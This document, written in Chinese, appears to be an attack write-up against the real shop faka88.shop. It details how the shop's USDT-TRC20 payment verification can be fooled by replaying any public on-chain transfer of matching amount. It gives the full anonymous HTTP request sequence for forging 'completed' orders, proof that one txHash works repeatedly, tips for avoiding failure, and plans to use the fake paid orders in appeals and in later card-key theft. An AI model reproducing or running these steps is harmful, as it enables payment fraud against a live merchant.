# faka88.shop 自研 USDT-TRC20 支付校验：txHash 无一次性消费 + 无订单时效校验

## 结论
`POST /payment/{channel}/verify` 对链上转账做的是**真实**匹配：from / to / contract / amount 全部逐字段比对。
缺失的只有两点：
1. txHash 没有唯一性/消费记录 —— 同一笔转账可以反复用于不同订单；
2. 没有时间窗 —— 转账时间早于订单创建时间也接受（实测用 2026-11-01 的 tx 支付 2026-11-13 新建的订单）。

结果：匿名、零成本、零登录地把任意多个订单置为「订单状态：已完成」，并写入「实际支付价格」。

## 前置条件
- 商品可匿名下单：`GET /buy/<id>` → 200，页面含 `name="_token"`，价格与库存可读（本例 id=26，单价 95.00，库存上限 691）。
- 能从 `/bill/<order_sn>` 页面拿到本单收款地址与 USDT 合约地址。
- 一笔金额与订单总额**完全相等**的公开 USDT-TRC20 转账 txHash：任意时间、任意付款人、任意来源，只要链上可查。收款地址仍需等于本单收款地址（该字段被真校验）。
- 无需登录态、无需 Cookie、无需 _token、无需签名；`/payment/*/verify` 不在鉴权链上。

## 完整请求序列（零 Cookie）

### 1) 下单
```
GET /buy/26 HTTP/1.1
Host: www.faka88.shop
```
→ 200，含 `name="_token"`、`$95.00`、库存 691

```
POST /create-order HTTP/1.1
Host: www.faka88.shop
Content-Type: application/x-www-form-urlencoded

_token=<页面token>&id=26&gid=26&email=test@mailinator.com&by_amount=1&payway=23
```
→ 302 `Location: /bill/<ORDER_SN>`
说明：金额由服务端按 `单价 × by_amount` 重算，`by_amount=1000` 因超库存 691 被拒。

### 2) 取通道参数
从 `/bill/<ORDER_SN>` 页面的 JS / 二维码数据里取：
- `toAddress`：本单收款地址
- `usdtContractAddress`：USDT-TRC20 合约，通常 `TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t`

### 3) 链上挑一笔同额转账
```
curl -s "https://apilist.tronscanapi.com/api/transaction-info?hash=<TXHASH>"
# 或 https://api.trongrid.io/wallet/gettransactioninfobyid
```
判定可用：`ret=SUCCESS`、`contract_address=TR7...`、`to_address=本单收款地址`、`amount`（十进制）= 订单总额（精确到 1e-6）。

### 4) 核心请求
`channel` 段是支付通道名（trc20 类通道），以 `/bill` 页面实际提交地址为准。
```
POST /payment/<channel>/verify HTTP/1.1
Host: www.faka88.shop
Content-Type: application/json

{"order_sn":"<ORDER_SN>",
 "userAddress":"<该 tx 的 from 地址>",
 "toAddress":"<本单收款地址>",
 "usdtContractAddress":"TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t",
 "txHash":"<64 位十六进制 txid>"}
```
→ `success`

### 5) 判据
```
GET /detail-order-sn/<ORDER_SN>
```
→ 页面回显「订单状态：已完成」「实际支付价格：<金额>」

### 6) 重放证明
再建一单（同价即可），第 4 步 `txHash` **不变** → 仍 `success`，第二个订单同样「已完成」。

## 差分/反证（用来证明是「逻辑缺失」而非「全盘不校验」）
| 变体 | 返回 |
|---|---|
| toAddress / userAddress / contract 任一错误 | 「未找到匹配的TRC20转账记录」|
| 金额不等（95 元订单提交 1000.8 USDT 的真实 tx） | `{"success":false,"message":"转账金额不匹配，预期: 95.000000, 实际: 1000.800000"}` |
| 金额相等但时间早于订单（2026-11-01 的 tx → 2026-11-13 的订单） | `success`，订单完成 |
| 同一 txHash 用于第二个订单 | `success`，订单完成 |

## 影响与边界
- 影响：匿名批量伪造「已支付」订单，污染订单状态与财务对账；可作为客服/人工发货申诉的依据；为后续取货面准备「已支付」订单池。
- 边界（实测）：该自研接口只写订单状态与实际支付价格，**不调用发卡流程**（`OrderProcessService::completedOrder` 未触发），两笔被置完成的订单在 `/detail-order-sn` 的兑换凭证 textarea 为空。要拿卡密需另行寻找发卡/取货路径。

## 常见失败原因
1. 金额不精确相等（差 1e-6 也拒），注意单价 × 数量后的取整规则。
2. `userAddress` 填的不是该 tx 的 from 地址。
3. tx 未成功、不在该收款地址、或合约地址写错。
4. `order_sn` 不存在 / 已完成，接口行为不同。
5. channel 段拼错 → 404，需从 `/bill` 页面 JS 取真实提交路径。